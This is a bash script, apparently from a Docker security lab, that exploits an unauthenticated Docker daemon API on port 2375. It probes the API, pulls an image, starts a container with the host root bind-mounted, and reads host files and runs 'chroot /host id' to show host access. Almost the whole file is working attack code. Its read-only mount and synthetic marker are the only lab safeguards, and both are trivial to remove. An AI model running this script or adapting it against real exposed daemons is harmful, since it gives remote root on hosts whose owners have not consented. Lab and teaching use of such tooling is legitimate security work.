#!/usr/bin/env bash
# =============================================================================
#  04c — ESCAPE via an exposed Docker API over TCP 2375 (Pillar 3, path C).
#  An unauthenticated daemon API lets a remote attacker start a host-mounting
#  container -> host reach. This is the technique behind the Shodan 2375 numbers.
#  Mounts the host read-only and proves via the synthetic marker. LAB ONLY.
#       bash escape-tcp-2375.sh [host] [port]      # default: api-exposed 2375
#  Run from the ATTACKER box or any host that can reach the API.
# =============================================================================
set -uo pipefail
HOST="${1:-api-exposed}"; PORT="${2:-2375}"
API="http://$HOST:$PORT"; IMG="ubuntu:22.04"
RESULT="INCONCLUSIVE"; MARKER="DOCKER-SEC-LAB host proof"
msg(){ printf '\033[1;31m[escape]\033[0m %s\n' "$*"; }
done_rc(){ echo "RESULT: $RESULT"; }

command -v curl >/dev/null 2>&1 || { echo "need curl"; echo "RESULT: ERROR"; exit 1; }
msg "Probing Docker API at $API ..."
ver=$(curl -s --max-time 5 "$API/version" || true)
if ! printf '%s' "$ver" | grep -q '"ApiVersion"'; then
  msg "No unauthenticated Docker API at $API"; RESULT="NOT_APPLICABLE"; done_rc; exit 2
fi
msg "Unauthenticated API reachable: $(printf '%s' "$ver" | sed -n 's/.*"Version":"\([^"]*\)".*/daemon \1/p')"

# Ensure the image exists on the remote daemon (pull if needed).
if ! curl -s "$API/images/$IMG/json" | grep -q '"Id"'; then
  curl -s -X POST "$API/images/create?fromImage=ubuntu&tag=22.04" >/dev/null || true
fi

payload='{"Image":"'"$IMG"'","Tty":true,"Cmd":["/bin/sh","-c","echo host hostname: $(cat /host/etc/hostname 2>/dev/null); echo host marker:; cat /host/root/HOST_PROOF.txt 2>/dev/null; echo exec as: $(chroot /host id 2>/dev/null)"],"HostConfig":{"Binds":["/:/host:ro"]}}'
id=$(curl -s -H 'Content-Type: application/json' -d "$payload" "$API/containers/create" | sed -n 's/.*"Id":"\([a-f0-9]*\)".*/\1/p')
if [ -z "$id" ]; then msg "container create failed"; RESULT="ERROR"; done_rc; exit 3; fi
curl -s -X POST "$API/containers/$id/start" >/dev/null || { msg "start failed"; RESULT="ERROR"; }
curl -s -X POST "$API/containers/$id/wait" >/dev/null || true
out=$(curl -s "$API/containers/$id/logs?stdout=1&stderr=1")
curl -s -X DELETE "$API/containers/$id" >/dev/null || true

echo "---------------- HOST PROOF (remote, via API) ----------------"
echo "$out"
echo "--------------------------------------------------------------"
if printf '%s' "$out" | grep -q "$MARKER"; then
  RESULT="SUCCESS"; msg "ESCAPE $RESULT: an exposed 2375 API == remote root on the host."
else
  [ "$RESULT" = "ERROR" ] || RESULT="INCONCLUSIVE"; msg "could not confirm the host marker -> $RESULT"
fi
done_rc
